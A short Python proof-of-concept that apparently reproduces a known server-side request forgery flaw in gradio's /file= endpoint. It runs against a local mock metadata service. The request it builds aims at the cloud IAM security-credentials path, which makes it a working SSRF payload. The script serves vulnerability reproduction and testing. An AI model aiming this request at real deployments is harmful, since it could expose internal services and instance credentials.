"""SNYK-PYTHON-GRADIO-6141123: gradio's GET /file=<URL> makes the server send a request to the
URL (utils.validate_url), including internal services (SSRF). The gradio app runs in-process and
the request is sent with its test client; 127.0.0.1:18261 is an internal metadata service."""
import http.server
import os
import threading

os.environ["GRADIO_ANALYTICS_ENABLED"] = "False"
import gradio as gr
from fastapi.testclient import TestClient

URL = "http://127.0.0.1:18261/latest/meta-data/iam/security-credentials/"


class Metadata(http.server.BaseHTTPRequestHandler):
    def do_HEAD(self):
        self.send_response(200)
        self.end_headers()

    do_GET = do_HEAD


srv = http.server.ThreadingHTTPServer(("127.0.0.1", 18261), Metadata)
threading.Thread(target=srv.serve_forever, daemon=True).start()

demo = gr.Interface(lambda s: s[::-1], "text", "text", allow_flagging="never")
client = TestClient(gr.routes.App.create_app(demo))
r = client.get(f"/file={URL}", follow_redirects=False)
print("HTTP", r.status_code, r.headers.get("location"))
